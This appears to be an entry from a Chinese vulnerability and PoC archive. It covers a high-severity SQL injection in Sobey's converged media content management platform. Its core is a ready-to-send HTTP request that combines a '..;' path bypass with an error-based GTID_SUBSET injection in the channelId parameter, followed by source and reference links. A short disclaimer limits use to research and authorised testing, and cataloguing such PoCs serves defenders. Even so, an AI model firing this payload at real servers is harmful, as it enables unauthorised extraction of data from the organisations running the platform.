---
title: 索贝融合媒体内容管理平台 countJztArticleGroupByChannel2 SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 索贝
product: 索贝融合媒体内容管理平台
published: '2025-09-16'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1967827069358444544
biupoc_url: https://poc.biu.life/ti/87USqWcxco0a3EM1PQMesdnntJuksM0FADnh3diGXDszGgqXgQA2mODqYBHrIPV2bI3Q6STcmkWlIzaajPTS7CsL20a2FxjMuGWEEOLmYBmZURIDB4xsoPBulkEweJs_2dnYLgQhXopCqjuxTAE
references:
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://www.ddpoc.com/DVB-2025-10210.html
- https://bdziyi.com/60343/
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/11
- https://www.ddpoc.com/DVB-2025-10213.html
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/15
- https://www.gm7.org/archives/32778
---

# 索贝融合媒体内容管理平台 countJztArticleGroupByChannel2 SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/87USqWcxco0a3EM1PQMesdnntJuksM0FADnh3diGXDszGgqXgQA2mODqYBHrIPV2bI3Q6STcmkWlIzaajPTS7CsL20a2FxjMuGWEEOLmYBmZURIDB4xsoPBulkEweJs_2dnYLgQhXopCqjuxTAE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：索贝融合媒体内容管理平台
- **收录日期**：2025-09-16
- **PoC 状态**：Public

## 描述

索贝融合媒体内容管理平台 countJztArticleGroupByChannel2 SQL注入漏洞

## PoC

```http
GET /sobey-mchEditor/js/..;/mch/Jzt/statistics/countJztArticleGroupByChannel2?siteCode=&token=&userCode=admin&channelId=1&catalogid=1&channelId=1+AND+GTID_SUBSET%28CONCAT%280x7e%2C%28SELECT+%28ELT%281709%3D1709%2C1%29%29%29%2Cmd5%281%29%29%2C1709%29 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_索贝融合媒体内容管理平台-countjztarticlegroupbychannel2-sql注入漏洞.http`](../../pocs/2025/2025_索贝融合媒体内容管理平台-countjztarticlegroupbychannel2-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1967827069358444544
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://www.ddpoc.com/DVB-2025-10210.html
- https://bdziyi.com/60343/
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/11
- https://www.ddpoc.com/DVB-2025-10213.html
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/15
- https://www.gm7.org/archives/32778
